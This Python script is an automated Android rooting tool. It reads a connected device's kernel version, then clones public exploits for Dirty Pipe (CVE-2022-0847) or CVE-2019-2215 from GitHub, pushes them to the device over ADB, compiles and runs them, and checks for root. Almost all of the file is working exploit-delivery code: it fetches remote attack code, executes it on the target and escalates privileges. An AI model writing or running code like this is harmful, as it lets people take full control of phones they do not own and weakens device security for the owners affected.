import os
import subprocess
import argparse
import sys
import time
import zipfile
import tempfile
import tempfile

class AndroidRooter:
    def __init__(self, device_id=None):
        self.device_id = device_id
        self.temp_dir = tempfile.mkdtemp()
        
    def get_device_info(self):
        """Get device info"""
        cmd = ["adb", "devices"]
        if self.device_id:
            cmd.extend(["-s", self.device_id])
            
        result = subprocess.run(cmd, capture_output=True, text=True)
        output = result.stdout.strip()
        
        if "unauthorized" in output:
            print("[-] Device unauthorized. Please enable USB debugging.")
            return None
            
        # Check if any device is actually attached
        lines = output.split('\n')
        # Filter out the header "List of devices attached" and empty lines
        devices = [line for line in lines if line.strip() and "List of devices attached" not in line]
        
        if not devices:
            print("[-] No Android device found. Please connect a device via USB.")
            return None
            
        print(f"[*] Found device: {devices[0]}")
        return result.stdout
    
    def get_kernel_version(self):
        """Get device kernel version"""
        try:
            result = subprocess.run(
                ["adb", "shell", "uname", "-r"],
                capture_output=True,
                text=True
            )
            if result.returncode == 0:
                kernel_str = result.stdout.strip()
                print(f"[*] Kernel version: {kernel_str}")
                return kernel_str
        except:
            pass
        return None

    def parse_version(self, version_str):
        """Parse version string to tuple of ints"""
        try:
            # Remove any suffix like -android12-9-g...
            clean_ver = version_str.split('-')[0]
            return tuple(map(int, clean_ver.split('.')))
        except:
            return (0, 0, 0)

    # --- Dirty Pipe (CVE-2022-0847) ---
    def download_dirtypipe(self):
        """Download Dirty Pipe exploit (polygraphene)"""
        print("[*] Downloading Dirty Pipe exploit (polygraphene)...")
        try:
            repo_url = "https://github.com/polygraphene/DirtyPipe-Android.git"
            if os.path.exists(self.temp_dir + "/exploit_dp"):
                subprocess.run(["rm", "-rf", self.temp_dir + "/exploit_dp"])
            subprocess.run(["git", "clone", repo_url, self.temp_dir + "/exploit_dp"], check=True)
            return True
        except Exception as e:
            print(f"[-] Failed to download Dirty Pipe exploit: {e}")
            return False

    def install_dirtypipe(self):
        """Push Dirty Pipe exploit to device"""
        print("[*] Pushing Dirty Pipe exploit to device...")
        try:
            remote_dir = "/data/local/tmp/dirtypipe_poly"
            subprocess.run(["adb", "shell", "rm", "-rf", remote_dir], check=False)
            
            cmd = ["adb", "push", self.temp_dir + "/exploit_dp", remote_dir]
            if self.device_id:
                cmd.insert(2, "-s")
                cmd.insert(3, self.device_id)
            subprocess.run(cmd, check=True)
            
            cmd_chmod = ["adb", "shell", "chmod", "-R", "777", remote_dir]
            if self.device_id:
                cmd_chmod.insert(2, "-s")
                cmd_chmod.insert(3, self.device_id)
            subprocess.run(cmd_chmod, check=True)
            return True
        except Exception as e:
            print(f"[-] Dirty Pipe installation failed: {e}")
        return False

    def run_dirtypipe(self):
        """Run Dirty Pipe exploit"""
        print("[*] Preparing to run Dirty Pipe exploit...")
        remote_dir = "/data/local/tmp/dirtypipe_poly"
        
        try:
            # Check for compiler
            check_cc = subprocess.run(["adb", "shell", "which", "gcc"], capture_output=True, text=True)
            check_clang = subprocess.run(["adb", "shell", "which", "clang"], capture_output=True, text=True)
            
            compiler = None
            if check_cc.returncode == 0 and check_cc.stdout.strip():
                compiler = "gcc"
            elif check_clang.returncode == 0 and check_clang.stdout.strip():
                compiler = "clang"
                
            if compiler:
                print(f"[*] Found compiler: {compiler}")
                subprocess.run(["adb", "shell", f"cd {remote_dir} && {compiler} -o exploit exploit.c"], check=True)
                print("[*] Running compiled exploit...")
                subprocess.run(["adb", "shell", f"cd {remote_dir} && ./exploit"], check=True)
            else:
                print("[-] No compiler found on device.")
                print("[-] Please compile 'exploit.c' for aarch64 manually and push it.")
                return False

            return self.check_root()
        except Exception as e:
            print(f"[-] Dirty Pipe execution failed: {e}")
            return False

    # --- CVE-2019-2215 ---
    def download_cve_2019_2215(self):
        """Download CVE-2019-2215 exploit"""
        print("[*] Downloading CVE-2019-2215 exploit...")
        try:
            # Using a well-known PoC repo
            repo_url = "https://github.com/kangtastic/cve-2019-2215.git"
            if os.path.exists(self.temp_dir + "/exploit_2215"):
                subprocess.run(["rm", "-rf", self.temp_dir + "/exploit_2215"])
            subprocess.run(["git", "clone", repo_url, self.temp_dir + "/exploit_2215"], check=True)
            return True
        except Exception as e:
            print(f"[-] Failed to download CVE-2019-2215 exploit: {e}")
            return False

    def install_cve_2019_2215(self):
        """Push CVE-2019-2215 exploit to device"""
        print("[*] Pushing CVE-2019-2215 exploit to device...")
        try:
            remote_dir = "/data/local/tmp/cve_2019_2215"
            subprocess.run(["adb", "shell", "rm", "-rf", remote_dir], check=False)
            
            cmd = ["adb", "push", self.temp_dir + "/exploit_2215", remote_dir]
            if self.device_id:
                cmd.insert(2, "-s")
                cmd.insert(3, self.device_id)
            subprocess.run(cmd, check=True)
            
            cmd_chmod = ["adb", "shell", "chmod", "-R", "777", remote_dir]
            if self.device_id:
                cmd_chmod.insert(2, "-s")
                cmd_chmod.insert(3, self.device_id)
            subprocess.run(cmd_chmod, check=True)
            return True
        except Exception as e:
            print(f"[-] CVE-2019-2215 installation failed: {e}")
        return False

    def run_cve_2019_2215(self):
        """Run CVE-2019-2215 exploit"""
        print("[*] Preparing to run CVE-2019-2215 exploit...")
        remote_dir = "/data/local/tmp/cve_2019_2215"
        
        try:
            # This repo typically has a 'poc' binary or source. 
            # We'll try to compile if source exists, or run if binary exists.
            # Usually these need compilation.
            
            check_cc = subprocess.run(["adb", "shell", "which", "gcc"], capture_output=True, text=True)
            check_clang = subprocess.run(["adb", "shell", "which", "clang"], capture_output=True, text=True)
            
            compiler = None
            if check_cc.returncode == 0 and check_cc.stdout.strip():
                compiler = "gcc"
            elif check_clang.returncode == 0 and check_clang.stdout.strip():
                compiler = "clang"
                
            if compiler:
                print(f"[*] Found compiler: {compiler}")
                # The source file is usually poc.c or similar
                subprocess.run(["adb", "shell", f"cd {remote_dir} && {compiler} -o poc poc.c"], check=True)
                print("[*] Running compiled exploit...")
                subprocess.run(["adb", "shell", f"cd {remote_dir} && ./poc"], check=True)
            else:
                print("[-] No compiler found. Attempting to run 'poc' if pre-compiled...")
                # Try running it directly in case user pushed a binary
                subprocess.run(["adb", "shell", f"cd {remote_dir} && ./poc"], check=False)

            return self.check_root()
        except Exception as e:
            print(f"[-] CVE-2019-2215 execution failed: {e}")
            return False

    def check_root(self):
        """Check if root was achieved"""
        time.sleep(2)
        result = subprocess.run(
            ["adb", "shell", "su", "-c", "id"],
            capture_output=True,
            text=True
        )
        if "uid=0" in result.stdout:
            print("[+] Device rooted successfully!")
            return True
        else:
            print("[-] Rooting failed.")
            return False

    def cleanup(self):
        """Clean up temporary files"""
        try:
            subprocess.run(["rm", "-rf", self.temp_dir])
        except:
            pass
    
    def run(self):
        """Run the rooting process"""
        print("[*] Starting Android Root Tool...")
        
        if not self.get_device_info():
            return False
            
        kernel_ver_str = self.get_kernel_version()
        if not kernel_ver_str:
            print("[-] Could not determine kernel version.")
            return False
            
        kernel_ver = self.parse_version(kernel_ver_str)
        print(f"[*] Detected Kernel: {kernel_ver}")
        
        # Dispatch based on kernel version
        if kernel_ver >= (5, 8, 0):
            print("[*] Kernel >= 5.8 detected. Using Dirty Pipe (CVE-2022-0847)...")
            if self.download_dirtypipe() and self.install_dirtypipe():
                self.run_dirtypipe()
        elif kernel_ver >= (3, 18, 0): # Broad range, but 2215 covers many 3.18, 4.4, 4.9, 4.14
            print("[*] Older kernel detected. Attempting CVE-2019-2215...")
            if self.download_cve_2019_2215() and self.install_cve_2019_2215():
                self.run_cve_2019_2215()
        else:
            print("[-] Kernel version too old or unsupported by included exploits.")
            
        self.cleanup()
        return True

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Android Root Tool")
    parser.add_argument("--device", "-d", help="Device ID")
    args = parser.parse_args()
    
    rooter = AndroidRooter(args.device)
    if not rooter.run():
        sys.exit(1)